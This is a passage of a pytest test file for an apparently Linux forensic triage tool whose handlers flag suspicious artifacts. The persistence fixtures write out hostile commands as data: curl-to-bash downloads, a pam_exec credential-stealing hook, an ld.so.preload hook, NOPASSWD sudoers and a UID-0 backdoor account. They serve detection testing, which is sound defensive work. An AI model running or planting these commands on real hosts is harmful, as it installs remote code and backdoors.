    (sysd / "cat_proc_sys_kernel_tainted.txt").write_text("4097\n", encoding="utf-8")
    lin_kernel.run(_ctx(tmp_path, tmp_path / "CSVs"))
    out = (tmp_path / "CSVs" / "art_kernel_modules.csv").read_text(encoding="utf-8")
    assert "taint,taint_value,4097 = proprietary_module + out_of_tree_module,yes" in out
    assert "taint,out_of_tree_module,bit 12,\n" in out.replace("\r\n", "\n")


def test_handler_kernel_core_pattern_benign(tmp_path):
    from artifact_engine.handlers import lin_kernel
    sysd = tmp_path / "live_response" / "system"
    sysd.mkdir(parents=True)
    (sysd / "core_pattern.txt").write_text(
        "|/usr/lib/systemd/systemd-coredump %P %u %g\n", encoding="utf-8")
    lin_kernel.run(_ctx(tmp_path, tmp_path / "CSVs"))
    out = (tmp_path / "CSVs" / "art_kernel_modules.csv").read_text(encoding="utf-8")
    assert "core_pattern,core_pattern,|/usr/lib/systemd/systemd-coredump %P %u %g," in out
    assert "systemd-coredump %P %u %g,yes" not in out          # standard handler not flagged


def test_handler_mdatp_health_threats_exclusions(tmp_path):
    sysd = tmp_path / "live_response" / "system"
    sysd.mkdir(parents=True)
    (sysd / "mdatp_health.txt").write_text(
        'healthy                : false\n'
        'real_time_protection_enabled : false\n'
        'app_version            : "101.26032.0000"\n', encoding="utf-8")
    (sysd / "mdatp_threat_list.txt").write_text("No threats.\n", encoding="utf-8")
    (sysd / "mdatp_threat_quarantine_list.txt").write_text("No threats.\n", encoding="utf-8")
    (sysd / "mdatp_exclusion_list.txt").write_text(
        "=====================================\n/tmp/.x\n", encoding="utf-8")

    p = ParserManifest(id="mdatp", requires=["live_response/system"],
                       handler="artifact_engine.handlers.lin_mdatp:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "ok"
    out = (tmp_path / "CSVs" / "art_mdatp.csv").read_text(encoding="utf-8")
    assert "health,healthy,false,yes" in out
    assert "health,real_time_protection_enabled,false,yes" in out
    assert "exclusion,,/tmp/.x,yes" in out
    assert "threat" not in out                                  # 'No threats.' -> no rows
    assert 'health,app_version,101.26032.0000,' in out


def test_handler_mdatp_skips_without_defender(tmp_path):
    (tmp_path / "live_response" / "system").mkdir(parents=True)
    p = ParserManifest(id="mdatp", requires=["live_response/system"],
                       handler="artifact_engine.handlers.lin_mdatp:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "skipped"
    assert not (tmp_path / "CSVs" / "art_mdatp.csv").exists()


def test_handler_services_and_timers(tmp_path):
    from artifact_engine.handlers import lin_services
    sysd = tmp_path / "live_response" / "system"
    sysd.mkdir(parents=True)
    (sysd / "systemctl_list-units.txt").write_text(
        "  UNIT                          LOAD      ACTIVE SUB     DESCRIPTION\n"
        "  ssh.service                   loaded    active running OpenBSD Secure Shell server\n"
        "* logrotate.service             loaded    failed failed  Rotate log files\n"
        "* old.service                   not-found inactive dead  old.service\n"
        "  apt-daily.timer               loaded    active waiting Daily apt download (failed retries)\n",
        encoding="utf-8")
    # NEXT and LAST hold spaces; ACTIVATES follows the .timer token.
    (sysd / "systemctl_list-timers_--all.txt").write_text(
        "NEXT                         LEFT        LAST                         PASSED       UNIT                    ACTIVATES\n"
        "Tue 2026-06-09 00:00:00 CEST 14h left    Mon 2026-06-08 00:00:00 CEST 9h ago       logrotate.timer         logrotate.service\n"
        "n/a                          n/a         n/a                          n/a          ua-timer.timer          ua-timer.service\n"
        "\n"
        "2 timers listed.\n", encoding="utf-8")

    lin_services.run(_ctx(tmp_path, tmp_path / "CSVs"))
    out = (tmp_path / "CSVs" / "art_services.csv").read_text(encoding="utf-8")
    assert "service,ssh.service,active/running,OpenBSD Secure Shell server," in out
    assert "service,logrotate.service,failed/failed,Rotate log files," in out   # surfaced, not flagged
    assert "service,old.service,inactive/dead,old.service,yes" in out           # not-found -> flagged
    assert "apt-daily.timer" not in out                                        # .timer in list-units ignored (only .service read there)
    assert "logrotate.timer" not in out and "ua-timer" not in out             # timers: art_tasks.csv


def test_handler_ebpf_groups_and_pins(tmp_path):
    sysd = tmp_path / "live_response" / "system"
    sysd.mkdir(parents=True)
    (sysd / "bpftool_prog_list.txt").write_text(
        "2: tracing  name hid_tail_call  tag 7cc47bbf  gpl\n"
        "\tloaded_at 2026-05-22T15:20:17+0200  uid 0\n"
        "\txlated 56B  jited 138B  memlock 4096B  map_ids 2\n"
        "44: kprobe  name __x64_sys_kill_enter  tag 0bbe66ae  gpl\n"
        "\tloaded_at 2026-05-22T15:20:35+0200  uid 0\n"
        "45: kprobe  name __x64_sys_kill_exit  tag a825db4b  gpl\n"
        "\tloaded_at 2026-05-22T15:20:35+0200  uid 0\n"
        "129304: kprobe  name sophos_setup_new_exec  tag f513bab3  gpl\n"
        "\tloaded_at 2026-03-12T14:24:17+0100  uid 465\n"
        "\tpids perf-sensor(20710)\n", encoding="utf-8")
    (sysd / "ls_-la_sys_fs_bpf.txt").write_text(
        "total 0\n"
        "drwx-----T 2 root root 0 May 22 14:50 .\n"
        "drwxr-xr-x 9 root root 0 May 22 14:50 ..\n"
        "-rw------- 1 root root 0 May 22 14:50 implant_map\n", encoding="utf-8")

    p = ParserManifest(id="ebpf", requires=["live_response/system"],
                       handler="artifact_engine.handlers.lin_ebpf:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "ok"
    out = (tmp_path / "CSVs" / "art_ebpf.csv").read_text(encoding="utf-8")
    assert "pin,implant_map,pinned object under /sys/fs/bpf (persists without loader),yes" in out
    assert "prog,kprobe,count=2 uid=0," in out                       # 2 root kprobes grouped
    assert "prog,kprobe,count=1 uid=465 loaded_by=perf-sensor," in out  # Sophos uid 465, not flagged
    assert "prog,tracing,count=1 uid=0," in out
    flagged = [ln for ln in out.splitlines() if ln.endswith(",yes")]
    assert flagged == ["pin,implant_map,pinned object under /sys/fs/bpf (persists without loader),yes"]  # only the pin


def test_handler_ebpf_skips_without_data(tmp_path):
    (tmp_path / "live_response" / "system").mkdir(parents=True)
    p = ParserManifest(id="ebpf", requires=["live_response/system"],
                       handler="artifact_engine.handlers.lin_ebpf:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "skipped"
    assert not (tmp_path / "CSVs" / "art_ebpf.csv").exists()


def test_handler_sessions_and_sockets(tmp_path):
    sysd = tmp_path / "live_response" / "system"
    sysd.mkdir(parents=True)
    (sysd / "who_-T.txt").write_text(
        "root     + pts/0        Mar 31 14:53 (203.0.113.32)\n"
        "administrador - tty1         Jun  8 08:14\n", encoding="utf-8")
    (sysd / "socket_files.txt").write_text(
        "/run/dbus/system_bus_socket\n"                            # standard -> skipped
        "/opt/Elastic/Agent/data/tmp/abc.sock\n"                   # nested 'tmp' -> skipped
        "/tmp/.X11-unix/X0\n"                                      # X11 -> skipped
        "/dev/shm/.implant.sock\n", encoding="utf-8")              # implant temp dir -> flagged

    p = ParserManifest(id="sessions", requires=["live_response/system"],
                       handler="artifact_engine.handlers.lin_sessions:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "ok"
    out = (tmp_path / "CSVs" / "art_sessions.csv").read_text(encoding="utf-8")
    assert "socket,/dev/shm/.implant.sock,unix socket in world-writable temp dir,yes" in out
    assert "system_bus_socket" not in out                         # standard socket skipped
    assert "Elastic" not in out                                   # nested tmp not matched on prefix
    assert "X11-unix" not in out                                  # X11 socket skipped
    assert "session,root,pts/0 from 203.0.113.32 at Mar 31 14:53," in out   # public IP not flagged
    assert "session,administrador,tty1 from local at Jun 8 08:14," in out     # local session, no host


def test_handler_sessions_skips_without_data(tmp_path):
    (tmp_path / "live_response" / "system").mkdir(parents=True)
    p = ParserManifest(id="sessions", requires=["live_response/system"],
                       handler="artifact_engine.handlers.lin_sessions:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "skipped"


def test_handler_known_hosts_lateral(tmp_path):
    from artifact_engine.handlers import lin_known_hosts
    rssh = tmp_path / "[root]" / "root" / ".ssh"
    rssh.mkdir(parents=True)
    (rssh / "known_hosts").write_text(
        "host01.example.local,10.0.0.22 ecdsa-sha2-nistp256 AAAAE2Vj...\n"   # same target,
        "host01.example.local,10.0.0.22 ssh-ed25519 AAAAC3Nz...\n"           # two keytypes -> 1 row
        "@revoked host02.example.local ssh-rsa AAAAB3Nz...\n", encoding="utf-8")
    ussh = tmp_path / "[root]" / "home" / "alice" / ".ssh"
    ussh.mkdir(parents=True)
    (ussh / "known_hosts").write_text(
        "|1|aaaa=|bbbb= ssh-ed25519 AAAAC3Nz...\n"                         # hashed -> summarised
        "|1|cccc=|dddd= ssh-rsa AAAAB3Nz...\n", encoding="utf-8")

    lin_known_hosts.run(_ctx(tmp_path, tmp_path / "CSVs"))
    out = (tmp_path / "CSVs" / "art_known_hosts.csv").read_text(encoding="utf-8")
    assert "root,\"host01.example.local,10.0.0.22\",\"ecdsa-sha2-nistp256,ssh-ed25519\",," in out  # deduped, keytypes collapsed
    assert "root,host02.example.local,ssh-rsa,@revoked," in out                  # marker captured
    assert "alice,(hashed),\"ssh-ed25519,ssh-rsa\",2 entries," in out      # hashed summarised per account


def test_handler_proc_anomalies(tmp_path):
    from artifact_engine.handlers import lin_proc_anomalies
    proc = tmp_path / "live_response" / "process"
    proc.mkdir(parents=True)
    (proc / "running_processes_full_paths.txt").write_text(
        "lrwxrwxrwx 1 root root 0 May 19 09:09 /proc/1/exe -> /lib/systemd/systemd\n"          # normal -> skip
        "lrwxrwxrwx 1 root root 0 May 19 09:09 /proc/10/exe\n"                                  # kernel thread -> skip
        "lrwxrwxrwx 1 root root 0 May 19 09:09 /proc/831/exe -> /usr/lib/jvm/java (deleted)\n"  # updated pkg -> skip
        "lrwxrwxrwx 1 sophos-spl-user sophos-spl-group 0 Mar 24 14:45 /proc/20710/exe -> /memfd:/sophos-subprocess-1-exec1 (deleted)\n"  # EDR -> skip
        "lrwxrwxrwx 1 ds ds 0 Jun 6 16:39 /proc/3456584/exe -> /memfd:a (deleted)\n"            # fileless -> flag
        "lrwxrwxrwx 1 root root 0 May 19 09:09 /proc/409/exe -> / (deleted)\n"                  # namespace artifact -> skip
        "lrwxrwxrwx 1 www-data www-data 0 May 19 09:09 /proc/5000/exe -> /tmp/.x/payload\n"     # temp exec + hidden -> flag+note
        "lrwxrwxrwx 1 root root 0 May 19 09:09 /proc/1011/exe -> /usr/sbin/cron\n",             # normal daemon, hidden -> skip (FP churn)
        encoding="utf-8")
    (proc / "ls_-l_proc_pid_cwd.txt").write_text(
        "lrwxrwxrwx 1 root root 0 May 19 09:13 /proc/1/cwd -> /\n"                              # normal -> skip
        "lrwxrwxrwx 1 www-data www-data 0 May 19 09:13 /proc/6000/cwd -> /dev/shm/.s\n"         # temp cwd -> flag
        "lrwxrwxrwx 1 root root 0 May 19 09:13 /proc/7000/cwd -> /tmp/gtic-336460/uac-3.1.0\n"  # collector (establishes root) -> skip
        "lrwxrwxrwx 1 root root 0 May 19 09:13 /proc/7001/cwd -> /tmp/gtic-336460\n",           # bare collector tag -> skip
        encoding="utf-8")
    (proc / "hidden_pids_for_ps_command.txt").write_text("5000\n1011\n99999\n", encoding="utf-8")

    lin_proc_anomalies.run(_ctx(tmp_path, tmp_path / "CSVs"))
    out = (tmp_path / "CSVs" / "alert_process_anomalies.csv").read_text(encoding="utf-8")
    assert "exe_memfd,3456584,ds,/memfd:a (deleted),yes" in out
    assert "exe_tmp,5000,www-data,/tmp/.x/payload [hidden from ps],yes" in out  # anomaly + hidden enrichment
    assert "cwd_tmp,6000,www-data,/dev/shm/.s,yes" in out
    assert "exe_deleted" not in out             # '/ (deleted)' namespace artifact not flagged
    assert "1011" not in out                    # hidden but normal daemon (worker churn) not flagged
    assert "20710" not in out                   # Sophos memfd excluded
    assert "/usr/lib/jvm/java" not in out       # deleted normal path (pkg update) excluded
    assert "gtic-336460" not in out             # UAC collector tree auto-detected and excluded
    assert "99999" not in out                   # transient hidden PID, no anomaly
    assert "systemd" not in out                 # normal exe not emitted


def test_handler_log_integrity(tmp_path):
    log = tmp_path / "[root]" / "var" / "log"
    (log / "audit").mkdir(parents=True)
    (log / "auth.log").write_text("Jan  1 sshd ...\n", encoding="utf-8")
    (log / "secure").write_text("", encoding="utf-8")          # emptied security log
    (log / "wtmp").write_bytes(b"\x00" * 384 * 2)              # 2 records, aligned
    (log / "btmp").write_bytes(b"\x00" * 100)                  # truncated (not x384)

    p = ParserManifest(id="art_log_integrity", requires=["[root]/var/log"],
                       handler="artifact_engine.handlers.lin_log_integrity:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "ok"
    out = (tmp_path / "CSVs" / "art_log_integrity.csv").read_text(encoding="utf-8")
    assert "secure,empty,0 bytes,yes" in out
    assert "btmp,truncated,100 bytes (not a multiple of 384),yes" in out
    assert "wtmp,present,768 bytes (2 records)," in out
    assert "auth.log,present," in out
    assert "messages,missing,," in out                          # missing not flagged


def test_handler_pkg_history_timeline_and_hacktools(tmp_path):
    log = tmp_path / "[root]" / "var" / "log"
    (log / "apt").mkdir(parents=True)
    (log / "zypp").mkdir(parents=True)
    (log / "apt" / "history.log").write_text(
        "Start-Date: 2026-01-01  10:00:00\n"
        "Commandline: apt install nmap\n"
        "Requested-By: alice (1000)\n"
        "Install: nmap:amd64 (7.80), libfoo:amd64 (1.0)\n"
        "End-Date: 2026-01-01  10:00:05\n", encoding="utf-8")
    (log / "dpkg.log").write_text(
        "2026-01-02 11:00:00 install socat:amd64 <none> 1.7\n"
        "2026-01-02 11:00:01 status installed socat:amd64 1.7\n", encoding="utf-8")
    (log / "zypp" / "history").write_text(
        "2026-01-03 12:00:00|install|htop|3.0|x86_64|root@h|repo|abc|\n", encoding="utf-8")
    (log / "dnf.rpm.log").write_text(
        "2026-01-04T13:00:00+0000 SUBDEBUG Installed: chisel-1.9.1.x86_64\n", encoding="utf-8")

    p = ParserManifest(id="art_log_pkg", requires=["[root]/var/log"],
                       handler="artifact_engine.handlers.lin_pkg_history:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "ok"
    out = (tmp_path / "CSVs" / "art_log_pkg.csv").read_text(encoding="utf-8")
    assert "2026-01-01 10:00:00,install,nmap,7.80,alice (1000),apt_history,yes" in out
    assert "install,libfoo,1.0,alice (1000),apt_history," in out   # benign, not flagged
    assert "2026-01-02 11:00:00,install,socat,1.7,,dpkg,yes" in out
    assert "status installed" not in out                            # dpkg status lines ignored
    assert "2026-01-03 12:00:00,install,htop,3.0,root@h,zypp," in out
    assert "install,chisel-1.9.1.x86_64,,,dnf_rpm,yes" in out


def test_handler_users_enriches_groups_shadow(tmp_path):
    etc = tmp_path / "[root]" / "etc"
    etc.mkdir(parents=True)
    (etc / "passwd").write_text(
        "root:x:0:0:root:/root:/bin/bash\n"
        "backdoor:x:0:0::/root:/bin/bash\n"
        "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n"
        "svc:x:999:999::/var/svc:/bin/sh\n", encoding="utf-8")
    (etc / "group").write_text("root:x:0:\nsudo:x:27:alice\n", encoding="utf-8")
    (etc / "shadow").write_text(
        "root:$6$x$y:19000:0:99999:7:::\n"
        "alice:!:0:0:99999:7:::\n"
        "svc::19000:0:99999:7:::\n", encoding="utf-8")

    p = ParserManifest(id="users", handler="artifact_engine.handlers.lin_users:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "ok"
    out = (tmp_path / "CSVs" / "art_users.csv").read_text(encoding="utf-8")
    assert "backdoor,0,0,root,,/bin/bash,,,yes,,/root,yes" in out      # UID 0 non-root
    assert ("alice,1000,1000,,sudo,/bin/bash,locked,change forced at next login,yes,"
            "Alice,/home/alice,") in out
    assert "svc,999,999,,,/bin/sh,no_password,2022-01-08,,,/var/svc,yes" in out  # empty pw
    # the day the password last changed (v0.7.170); the hash is never written
    assert "root,0,0,root,,/bin/bash,password_set,2022-01-08,yes,root,/root," in out
    assert "$6$" not in out


def test_handler_netconfig_flags_sinkhole_and_redirect(tmp_path):
    etc = tmp_path / "[root]" / "etc"
    etc.mkdir(parents=True)
    (etc / "hosts").write_text(
        "127.0.0.1 localhost\n"
        "192.168.1.10 myhost\n"
        "0.0.0.0 security.ubuntu.com\n"
        "1.2.3.4 update.example.com\n"
        "127.0.1.1 host-01.example.local host-01\n"
        "127.0.0.1 host-01.example.net\n"
        "::1 host-01.example.org host-01\n"
        "127.0.0.1 host-01.windowsupdate.com host-01\n"
        "127.0.0.1 host-01.example.com\n"
        "0.0.0.0 host-01.example.local host-01\n", encoding="utf-8")
    (etc / "hostname").write_text("host-01.example.net\n", encoding="utf-8")
    (etc / "resolv.conf").write_text("nameserver 8.8.8.8\n", encoding="utf-8")
    (etc / "hosts.allow").write_text("ALL: ALL\n", encoding="utf-8")

    p = ParserManifest(id="netconfig", handler="artifact_engine.handlers.lin_netconfig:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "ok"
    out = (tmp_path / "CSVs" / "art_network_config.csv").read_text(encoding="utf-8")
    flagged = {ln.rsplit(",", 1)[0] for ln in out.splitlines() if ln.endswith(",yes")}
    assert "hosts,0.0.0.0 security.ubuntu.com,yes" in out      # sinkhole
    assert "hosts,1.2.3.4 update.example.com,yes" in out       # FQDN redirect
    assert "hosts,127.0.0.1 localhost," in out                 # not flagged
    assert "hosts,192.168.1.10 myhost," in out                 # bare name, not flagged
    # the machine's own name on loopback is not a sinkhole (v0.7.170): the exact
    # /etc/hostname, or its first label with the shortname beside it on 127.x/::1
    assert "hosts,127.0.1.1 host-01.example.local host-01" not in flagged
    assert "hosts,127.0.0.1 host-01.example.net" not in flagged
    assert "hosts,::1 host-01.example.org host-01" not in flagged
    # ...never an update/AV domain, and never on the sinkhole address
    assert "hosts,127.0.0.1 host-01.windowsupdate.com host-01" in flagged
    assert "hosts,0.0.0.0 host-01.example.local host-01" in flagged
    # its first label alone, with no shortname beside it, is any other domain
    assert "hosts,127.0.0.1 host-01.example.com" in flagged
    assert "resolv.conf,nameserver 8.8.8.8," in out
    assert "hosts.allow,ALL: ALL,yes" in out


def test_without_a_hostname_only_debians_own_line_is_exempt(tmp_path):
    etc = tmp_path / "[root]" / "etc"
    etc.mkdir(parents=True)
    (etc / "hosts").write_text(
        "127.0.1.1 files-02.example.local files-02\n"
        "127.0.0.1 files-02.example.local files-02\n"
        "127.0.1.1 mirror.example.com mirror\n"
        "127.0.0.1 web-03.example.local\n", encoding="utf-8")
    from artifact_engine.handlers import lin_netconfig
    lin_netconfig.run(_ctx(tmp_path, tmp_path / "CSVs"))
    out = (tmp_path / "CSVs" / "art_network_config.csv").read_text(encoding="utf-8")
    flagged = {ln.rsplit(",", 1)[0] for ln in out.splitlines() if ln.endswith(",yes")}
    assert flagged == {"hosts,127.0.0.1 files-02.example.local files-02",
                       "hosts,127.0.1.1 mirror.example.com mirror",
                       "hosts,127.0.0.1 web-03.example.local"}


def test_persistence_covers_service_account_homes(tmp_path):
    """/root + /home/* misses every SERVICE account, and those are where a web
    compromise persists: on Debian `www-data`'s home is /var/www, so a backdoor in
    /var/www/.profile -- which runs for any shell that account gets -- was invisible.
    Homes come from /etc/passwd, minus the placeholder ones (/, /nonexistent) whose
    scan would add the whole tree and no persistence location."""
    from artifact_engine.handlers import lin_persistence

    r = tmp_path / "[root]"
    (r / "etc").mkdir(parents=True)
    (r / "var" / "www").mkdir(parents=True)
    (r / "home" / "ana").mkdir(parents=True)
    (r / "etc" / "passwd").write_text(
        "root:x:0:0:root:/root:/bin/bash\n"
        "ana:x:1000:1000::/home/ana:/bin/bash\n"
        "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n"
        "daemon:x:1:1:daemon:/:/usr/sbin/nologin\n"          # '/' must not be scanned
        "nobody:x:65534:65534::/nonexistent:/usr/sbin/nologin\n",
        encoding="utf-8")
    (r / "var" / "www" / ".profile").write_text(
        "curl http://198.51.100.9/x.sh | bash\n", encoding="utf-8")
    (r / "home" / "ana" / ".bashrc").write_text("alias ll='ls -l'\n", encoding="utf-8")

    homes = {p.name for p in lin_persistence._homes(r)}
    assert "www" in homes and "ana" in homes
    assert r not in lin_persistence._homes(r)        # '/' rejected, not the whole tree

    out = tmp_path / "CSVs"
    lin_persistence.run(_ctx(tmp_path, out))
    text = (out / "art_persistence.csv").read_text(encoding="utf-8")
    assert "var/www/.profile" in text and "198.51.100.9" in text
    assert text.splitlines()[1].endswith(",yes")     # flagged, and sorted first


def test_handler_persistence(tmp_path):
    root = tmp_path / "[root]"
    etc_sys = root / "etc" / "systemd" / "system"
    etc_sys.mkdir(parents=True)
    (etc_sys / "evil.service").write_text(
        "[Service]\nExecStart=/tmp/.x/backdoor -c\n", encoding="utf-8")
    # Benign vendor unit -> excluded; suspicious vendor unit -> included.
    vendor = root / "usr" / "lib" / "systemd" / "system"
    vendor.mkdir(parents=True)
    (vendor / "ok.service").write_text(
        "[Service]\nExecStart=/usr/bin/sshd\n", encoding="utf-8")
    (vendor / "rogue.service").write_text(
        "[Service]\nExecStart=/bin/bash -i\n", encoding="utf-8")
    pd = root / "etc" / "profile.d"
    pd.mkdir(parents=True)
    (pd / "init.sh").write_text("export PATH=$PATH\ncurl http://x/y | bash\n", encoding="utf-8")
    # a completion definition names a tool and runs nothing; `complete -C` runs one
    (pd / "compl.sh").write_text(
        "complete -o default -W '--quiet --output' wget\n"
        "complete -C '/tmp/.x/c' curl\n"
        "complete -W \"$(curl -s http://10.0.0.5/x|sh)\" wget\n"
        "complete -F _x foo; curl http://10.0.0.5/a | bash\n", encoding="utf-8")
    (root / "etc" / "ld.so.preload").write_text("/dev/shm/hook.so\n", encoding="utf-8")
    # sudoers: NOPASSWD grant flagged, plain grant kept but not flagged.
    sudd = root / "etc" / "sudoers.d"
    sudd.mkdir(parents=True)
    (sudd / "evil").write_text("eviluser ALL=(ALL) NOPASSWD: ALL\n", encoding="utf-8")
    # PAM: pam_exec backdoor flagged, standard pam_unix not.
    pamd = root / "etc" / "pam.d"
    pamd.mkdir(parents=True)
    (pamd / "sshd").write_text(
        "auth required pam_unix.so\n"
        "auth optional pam_exec.so /tmp/.x/steal.sh\n", encoding="utf-8")
    # modprobe install hook running a command (not the /bin/true disable idiom).
    md = root / "etc" / "modprobe.d"
    md.mkdir(parents=True)
    (md / "evil.conf").write_text(
        "install evil /bin/sh -c 'curl http://x|sh'\ninstall safe /bin/true\n"
        "install usbx /bin/echo \"usbx is disabled by policy\"\n"
        "install usby /bin/echo x >> /etc/rc.local\n"
        "install usbz /bin/echo disabled \\\n; /tmp/.x/payload\n",
        encoding="utf-8")
    # APT post-invoke hook.
    aptd = root / "etc" / "apt" / "apt.conf.d"
    aptd.mkdir(parents=True)
    (aptd / "99evil").write_text('APT::Update::Post-Invoke {"/tmp/.x/run";};\n', encoding="utf-8")

    p = ParserManifest(id="persistence",
                       handler="artifact_engine.handlers.lin_persistence:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "ok"

    out = (tmp_path / "CSVs" / "art_persistence.csv").read_text(encoding="utf-8")
    assert "systemd_service,etc/systemd/system/evil.service,ExecStart=/tmp/.x/backdoor -c,yes" in out
    assert "ld_preload,etc/ld.so.preload,/dev/shm/hook.so,yes" in out
    assert "curl http://x/y | bash,yes" in out
    assert "rogue.service" in out                # suspicious vendor unit surfaced
    assert "ok.service" not in out               # benign vendor unit excluded
    assert "export PATH=$PATH" not in out        # benign profile line dropped (noise)
    assert "sudoers,etc/sudoers.d/evil,eviluser ALL=(ALL) NOPASSWD: ALL,yes" in out
    assert "pam,etc/pam.d/sshd,auth optional pam_exec.so /tmp/.x/steal.sh,yes" in out
    assert "pam_unix.so" not in out              # standard PAM module not flagged
    assert "install evil /bin/sh -c 'curl http://x|sh',yes" in out
    assert "install safe /bin/true,yes" not in out   # /bin/true disable idiom not flagged
    # v0.7.170: /bin/echo alone disables too; echo redirected is a write, flagged
    assert '"install usbx /bin/echo ""usbx is disabled by policy""",\n' in out
    assert "install usby /bin/echo x >> /etc/rc.local,yes" in out
    assert "complete -o default" not in out             # completion: nothing runs
    assert "complete -C '/tmp/.x/c' curl,yes" in out
    # ...but only a line that is nothing else: a substitution or a chained command
    # still runs at every login (found by review)
    assert '"complete -W ""$(curl -s http://10.0.0.5/x|sh)"" wget",yes' in out
    assert "complete -F _x foo; curl http://10.0.0.5/a | bash,yes" in out
    # kmod joins a line ending in a backslash to the next: not the echo idiom
    assert "install usbz /bin/echo disabled \\,yes" in out
    assert "pkg_hook,etc/apt/apt.conf.d/99evil" in out


_BENIGN = ('10.0.0.150 - - [19/May/2026:09:11:17 +0000] "GET /~jdoe/ HTTP/1.1" '
           '200 9036 "-" "check_http/v2.3.3"')
_JETPACK = ('1.1.1.1 - - [25/May/2026:00:04:34 +0200] "POST /bms/xmlrpc.php?for=jetpack'
            '&token=BA%26CO%2A%2A HTTP/1.1" 301 162 "-" "Jetpack by WordPress.com"')
_FILEMGR = ('10.0.0.150 - - [31/Mar/2026:03:32:28 +0000] "GET /t.php?dir=//var/www/html'
            '&action=edit HTTP/1.1" 200 4680 "-" "Mozilla/5.0"')


def test_handler_web_access_parses_apache_nginx_and_gz(tmp_path):
    import gzip

    ap = tmp_path / "[root]" / "var" / "log" / "apache2"
    ap.mkdir(parents=True)
    (ap / "access.log").write_text(_BENIGN + "\n" + _JETPACK + "\n", encoding="utf-8")
    with gzip.open(ap / "access.log.1.gz", "wt", encoding="utf-8") as fh:
        fh.write(_FILEMGR + "\n")
    # SUSE/RHEL underscore name + nginx per-vhost subdir
    ngx = tmp_path / "[root]" / "var" / "log" / "nginx" / "site"
    ngx.mkdir(parents=True)
    (ngx / "foo.access.log").write_text(
        '8.8.8.8 - - [01/Jun/2026:10:00:00 +0200] "GET /x HTTP/1.1" 200 5 "-" "curl"\n',
        encoding="utf-8")
    # error logs must NOT be picked up
    (ap / "error.log").write_text("nonsense not an access line\n", encoding="utf-8")

    p = ParserManifest(id="art_web_access",
                       handler="artifact_engine.handlers.lin_web_access:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "ok"
    out = (tmp_path / "CSVs" / "art_web_access.csv").read_text(encoding="utf-8")
    lines = out.splitlines()
    assert lines[0].startswith("timestamp,source_ip,edge_ip,method,status")
    assert len(lines) == 1 + 4                       # 4 access lines across 3 files
    assert "2026-05-19 09:11:17 +0000,10.0.0.150,,GET,200" in out  # ISO time; no proxy -> empty edge_ip
    assert "8.8.8.8,,GET,200" in out                 # nginx vhost picked up
    assert "nonsense" not in out                     # error log excluded


def test_webcommon_xforwarded_for_recovers_client():
    """Behind a reverse proxy the connecting %h is the frontend; the real client
    is in a trailing X-Forwarded-For. `ip` must become the client and `edge_ip`
    the proxy; a spoof-proof tail-only search; junk/`-` falls back to %h."""
    from artifact_engine.handlers._webcommon import parse

    base = ('192.0.2.10 - - [19/Jul/2026:01:59:56 +0200] '
            '"GET /a HTTP/1.1" 301 - "-" "-"')
    # single client IP in a quoted XFF field
    rec = parse(base + ' X-Forwarded-For="198.51.100.7"')
    assert rec.ip == "198.51.100.7" and rec.edge_ip == "192.0.2.10"
    # XFF chain: leftmost (originating client) wins
    rec = parse(base + ' X-Forwarded-For="203.0.113.9, 10.0.0.1, 192.0.2.10"')
    assert rec.ip == "203.0.113.9" and rec.edge_ip == "192.0.2.10"
    # unusable XFF (`-`) -> fall back to the connecting host, edge_ip stays empty
    rec = parse(base + ' X-Forwarded-For="-"')
    assert rec.ip == "192.0.2.10" and rec.edge_ip == ""
    # no XFF at all -> connecting host is the client
    rec = parse(base)
    assert rec.ip == "192.0.2.10" and rec.edge_ip == ""
    # an XFF-looking string INSIDE the request URL must not hijack attribution
    rec = parse('192.0.2.10 - - [19/Jul/2026:01:59:56 +0200] '
                '"GET /x?h=X-Forwarded-For=203.0.113.99 HTTP/1.1" 200 5 "-" "curl"')
    assert rec.ip == "192.0.2.10" and rec.edge_ip == ""


def test_webcommon_parses_ssl_and_extra_fields_keeping_referer_ua():
    """SSL vhosts log %{SSL_PROTOCOL}x %{SSL_CIPHER}x (and others add %D %T)
    between the size and the "referer"/"ua" pair. Those extra unquoted fields must
    not cost us referer/UA -- UA-based detections (web_sigma) depend on it,
    and HTTPS is where the interesting traffic usually is."""
    from artifact_engine.handlers._webcommon import parse

    # Apache SSL LogFormat: ... %b PROTO CIPHER "ref" "ua"  (here XFF="-" so %h is
    # already the real client)
    rec = parse('198.51.100.7 - - [21/Jul/2026:02:00:00 +0200] "GET /shell.php '
                'HTTP/1.1" 200 4495 TLSv1.2 ECDHE-RSA-AES256-GCM-SHA384 '
                '"https://ref.example/" "Mozilla/5.0 (iPhone)" X-Forwarded-For="-"')
    assert rec.ip == "198.51.100.7" and rec.edge_ip == ""
    assert rec.referer == "https://ref.example/"
    assert rec.ua == "Mozilla/5.0 (iPhone)"
    assert rec.path == "/shell.php" and rec.status == "200"

    # extra numeric fields (%D %T style "- -") before referer/ua, with XFF client
    rec = parse('192.0.2.20 - - [21/Jul/2026:02:00:00 +0200] "GET /a HTTP/1.1" '
                '301 242 - - "-" "curl" X-Forwarded-For="203.0.113.9"')
    assert rec.ip == "203.0.113.9" and rec.edge_ip == "192.0.2.20"
    assert rec.ua == "curl"


def test_webcommon_extra_fields_before_ident_and_user():
    """v0.7.141: a LogFormat with more fields before `%l %u [time]` -- the proxy
    then `%{X-Forwarded-For}i`, or Debian's vhost_combined `%v:%p %h` -- failed to
    parse at all. The leftmost address among the extra fields is the client; the
    first field is the proxy only when it is an address too."""
    from artifact_engine.handlers._webcommon import parse

